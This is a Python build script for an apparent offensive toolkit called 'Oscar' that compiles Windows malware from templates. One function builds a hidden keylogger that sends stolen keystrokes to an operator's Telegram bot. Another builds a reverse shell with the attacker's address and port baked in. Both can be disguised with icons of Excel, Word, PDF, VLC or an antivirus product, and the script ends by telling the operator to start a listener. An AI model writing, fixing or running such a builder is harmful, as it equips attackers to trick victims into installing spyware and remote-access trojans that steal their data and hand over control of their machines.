#!/usr/bin/env python3

# Oscar payload builder.
#
# This rewrite fixes: wrong source paths (CPP-Payload/ never existed inthe repo), 
# missing dist/ folder, unchecked compiler results (the old
# code slept 13 seconds and declared victory), rc-files fed directly to
# g++ (they must go through windres), and compiler errors hidden in log.log.

import os
import re
import shutil
import subprocess

from colorama import Fore, Style
from modules import banner

# All paths resolved from the project root, so the builder works
# no matter which directory it is started from.
BASE_DIR = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
BUILD_DIR = os.path.join(BASE_DIR, "build")     # temp sources (gitignored)
DIST_DIR = os.path.join(BASE_DIR, "dist")       # final payloads (gitignored)
LOG_FILE = os.path.join(BASE_DIR, "log.log")    # compiler output

KEYLOGGER_TEMPLATE = os.path.join(BASE_DIR, "Payloads", "windows", "keylogger", "C++", "keylog.cpp")
REVSHELL_TEMPLATE = os.path.join(BASE_DIR, "Payloads", "windows", "reverse_shell", "C++", "shell.cpp")

ICONS = {
    "1": ("Excel", "icon/excel.ico"),
    "2": ("PDF", "icon/pdf.ico"),
    "3": ("VLC", "icon/vlc.ico"),
    "4": ("Powerpoint", "icon/powerpoint.ico"),
    "5": ("Word", "icon/word.ico"),
    "6": ("Counter Strike", "icon/Counter-Strike.ico"),
    "7": ("Adobe After Effects", "icon/Adobe-After-Effects.ico"),
    "8": ("Adobe Photoshop", "icon/Adobe-Photoshop.ico"),
    "9": ("Anti Virus", "icon/Anti-Virus.ico"),
}


# ------------------------------------------------------------------ helpers

def _pause():
    try:
        input(Fore.LIGHTMAGENTA_EX + "\n Back To The Menu ( Press Enter ... ) ")
    except (EOFError, KeyboardInterrupt):
        pass


def _ask(prompt):
    return input(prompt).strip()


def _valid_name(name):
    #The payload name becomes a file name: keep it boring and safe.
    return bool(re.fullmatch(r"[A-Za-z0-9][A-Za-z0-9_.-]*", name)) and ".." not in name


def _valid_token(token):
    return bool(token) and not any(c.isspace() for c in token)


def _valid_chat_id(chat_id):
    return bool(re.fullmatch(r"-?\d+", chat_id))   # channels start with -100...


def _check_tools(required):
    missing = [tool for tool in required if shutil.which(tool) is None]
    if missing:
        banner.Oscar_Banner()
        print(Fore.RED + "\n [-] Required tools not found on PATH: " + ", ".join(missing) + Style.RESET_ALL)
        print(Fore.YELLOW + "     Install MinGW-w64 (g++ / windres) first, e.g. from https://winlibs.com")
        _pause()
        return False
    return True


def _run(cmd):
    #Run a build command, write stdout+stderr to log.log, return exit code.
    with open(LOG_FILE, "w") as pylog:
        result = subprocess.run(cmd, cwd=BASE_DIR, stdout=pylog, stderr=subprocess.STDOUT)
    return result.returncode


def _show_log_tail(max_lines=30):
    #Show the tail of log.log so failures are visible, not hidden.
    try:
        with open(LOG_FILE, "r", errors="replace") as f:
            lines = f.read().splitlines()
    except OSError:
        return
    if lines:
        print(Fore.RED + "\n --- compiler output (last lines) ---")
        for line in lines[-max_lines:]:
            print(line)
        print("--- full output: log.log ---" + Style.RESET_ALL)


def _render_template(template_path, replacements):
    with open(template_path, "r", encoding="utf-8", errors="replace") as f:
        src = f.read()
    for old, new in replacements.items():
        src = src.replace(old, new)
    return src


def _compile_icon(icon_choice):
    #Compile resource.rc into an .o with windres. None = no icon.
    if shutil.which("windres") is None:
        print(Fore.LIGHTCYAN_EX + "\n [!] windres not found - the icon will be skipped." + Style.RESET_ALL)
        return None
    icon_path = os.path.join(BASE_DIR, ICONS[icon_choice][1]).replace("\\", "/")
    if not os.path.isfile(icon_path):
        print(Fore.LIGHTCYAN_EX + "\n [!] Icon file missing - the icon will be skipped." + Style.RESET_ALL)
        return None
    rc_path = os.path.join(BUILD_DIR, "resource.rc")
    obj_path = os.path.join(BUILD_DIR, "resource.o")
    with open(rc_path, "w") as rc_file:
        rc_file.write(f'IDI_ICON1 ICON "{icon_path}"\n')
    if _run(["windres", rc_path, "-O", "coff", "-o", obj_path]) != 0:
        print(Fore.LIGHTCYAN_EX + "\n [!] Icon compilation failed - the icon will be skipped." + Style.RESET_ALL)
        _show_log_tail()
        return None
    return obj_path


def _choose_icon():
    print(Fore.WHITE + "\n Please Enter The Icon Number\n")
    for number, (label, _) in ICONS.items():
        print(Fore.RED + " [" + number + "] " + Fore.WHITE + label)
    print()
    choice = _ask(Fore.LIGHTWHITE_EX + " Oscar" + Fore.RED + " (Get Icon Number)" + Fore.LIGHTWHITE_EX + " > ")
    if choice in ICONS:
        return choice
    print(Fore.LIGHTCYAN_EX + " Please select one of the desired options" + Style.RESET_ALL)
    return None


def _report(out_path, exit_code, note=None, failure_hint=None):
    #Check the real build result instead of sleeping and hoping.
    if exit_code != 0 or not os.path.isfile(out_path):
        banner.Oscar_Banner()
        print(Fore.RED + f"\n [-] Build FAILED (compiler exit code {exit_code})." + Style.RESET_ALL)
        if failure_hint:
            print(Fore.YELLOW + failure_hint)
        _show_log_tail()
        _pause()
        return False
    banner.Oscar_Banner()
    print(Fore.LIGHTGREEN_EX + f"\n [+] Payload generated: {out_path}" + Style.RESET_ALL)
    if note:
        print(Fore.YELLOW + note)
    _pause()
    return True


# ------------------------------------------------------------------ builders

def win_keylogger():
    try:
        banner.Oscar_Banner()
        if not _check_tools(["g++"]):
            return
        if not os.path.isfile(KEYLOGGER_TEMPLATE):
            print(Fore.RED + "\n [-] Keylogger template not found:\n     " + KEYLOGGER_TEMPLATE + Style.RESET_ALL)
            _pause()
            return

        get_payload_name = _ask(Fore.LIGHTWHITE_EX + " Oscar" + Fore.RED + " (Get Name Payloads)" + Fore.LIGHTWHITE_EX + " > ")
        if not _valid_name(get_payload_name):
            print(Fore.LIGHTCYAN_EX + " Please use a valid file name (A-Z a-z 0-9 _ - .)" + Style.RESET_ALL)
            _pause()
            return

        get_bot_token = _ask(Fore.LIGHTWHITE_EX + " Oscar" + Fore.RED + " (Get Bot Token)" + Fore.LIGHTWHITE_EX + " > ")
        if not _valid_token(get_bot_token):
            print(Fore.LIGHTCYAN_EX + " The bot token looks empty or contains spaces." + Style.RESET_ALL)
            _pause()
            return

        get_user_info = _ask(Fore.LIGHTWHITE_EX + " Oscar" + Fore.RED + " (Get User Info)" + Fore.LIGHTWHITE_EX + " > ")
        if not _valid_chat_id(get_user_info):
            print(Fore.LIGHTCYAN_EX + " The chat id must be numeric (channels include the leading -)." + Style.RESET_ALL)
            _pause()
            return

        os.makedirs(BUILD_DIR, exist_ok=True)
        os.makedirs(DIST_DIR, exist_ok=True)

        payload_src = _render_template(KEYLOGGER_TEMPLATE, {
            "YOUR_TELEGRAM_BOT_TOKEN": get_bot_token,
            "YOUR_CHAT_ID": get_user_info,
        })
        src_path = os.path.join(BUILD_DIR, "temp_keylog.cpp")
        with open(src_path, "w", encoding="utf-8") as f:
            f.write(payload_src)

        icon_choice = _choose_icon()
        resource_obj = _compile_icon(icon_choice) if icon_choice else None
        icon_note = None
        if icon_choice and resource_obj is None:
            icon_note = " [i] Built without a custom icon (see the message above)."

        out_path = os.path.join(DIST_DIR, get_payload_name + ".exe")
        cmd = ["g++", "-O2", "-o", out_path, src_path]
        if resource_obj:
            cmd.append(resource_obj)
        cmd += ["-mwindows", "-lcurl"]

        print(Fore.LIGHTCYAN_EX + "\n [*] Compiling - this can take a minute ..." + Style.RESET_ALL)
        exit_code = _run(cmd)
        _report(out_path, exit_code, icon_note,
                failure_hint="     Common causes: libcurl dev files missing (-lcurl),\n"
                             "     or a 64/32-bit mismatch between g++ and the curl build.")

    except (KeyboardInterrupt, EOFError):
        print(Fore.RED + "\n [!] Cancelled." + Style.RESET_ALL)
        _pause()
    except Exception as ex:
        print(Fore.RED + f"\n [-] Unexpected error: {ex}" + Style.RESET_ALL)
        _show_log_tail()
        _pause()


def win_reverse_shell():
    try:
        banner.Oscar_Banner()
        if not _check_tools(["g++"]):
            return
        if not os.path.isfile(REVSHELL_TEMPLATE):
            print(Fore.RED + "\n [-] Reverse shell template not found:\n     " + REVSHELL_TEMPLATE + Style.RESET_ALL)
            _pause()
            return

        name = _ask(Fore.LIGHTWHITE_EX + " Oscar" + Fore.RED + " (Get Name Payloads)" + Fore.LIGHTWHITE_EX + " > ")
        if not _valid_name(name):
            print(Fore.LIGHTCYAN_EX + " Please use a valid file name (A-Z a-z 0-9 _ - .)" + Style.RESET_ALL)
            _pause()
            return

        lhost = _ask(Fore.LIGHTWHITE_EX + " Oscar" + Fore.RED + " (LHOST - your IP)" + Fore.LIGHTWHITE_EX + " > ")
        if not _valid_token(lhost):
            print(Fore.LIGHTCYAN_EX + " The address looks empty or contains spaces." + Style.RESET_ALL)
            _pause()
            return

        lport = _ask(Fore.LIGHTWHITE_EX + " Oscar" + Fore.RED + " (LPORT - e.g. 4444)" + Fore.LIGHTWHITE_EX + " > ")
        if not re.fullmatch(r"\d{1,5}", lport) or not 1 <= int(lport) <= 65535:
            print(Fore.LIGHTCYAN_EX + " The port must be a number between 1 and 65535." + Style.RESET_ALL)
            _pause()
            return

        os.makedirs(BUILD_DIR, exist_ok=True)
        os.makedirs(DIST_DIR, exist_ok=True)

        # LHOST/LPORT are baked in at compile time with -D flags, so the
        # built .exe connects on its own with no arguments.
        out_path = os.path.join(DIST_DIR, name + ".exe")
        cmd = [
            "g++", "-O2", "-static",
            f'-DDEFAULT_LHOST="{lhost}"',
            f"-DDEFAULT_LPORT={lport}",
            "-o", out_path, REVSHELL_TEMPLATE,
            "-mwindows", "-lws2_32",
        ]

        print(Fore.LIGHTCYAN_EX + "\n [*] Compiling ..." + Style.RESET_ALL)
        exit_code = _run(cmd)
        _report(out_path, exit_code,
                note=f" [i] Start a listener first:  python Payloads/listeners/listener.py 0.0.0.0 {lport}")

    except (KeyboardInterrupt, EOFError):
        print(Fore.RED + "\n [!] Cancelled." + Style.RESET_ALL)
        _pause()
    except Exception as ex:
        print(Fore.RED + f"\n [-] Unexpected error: {ex}" + Style.RESET_ALL)
        _show_log_tail()
        _pause()


if __name__ == "__main__":
    win_keylogger()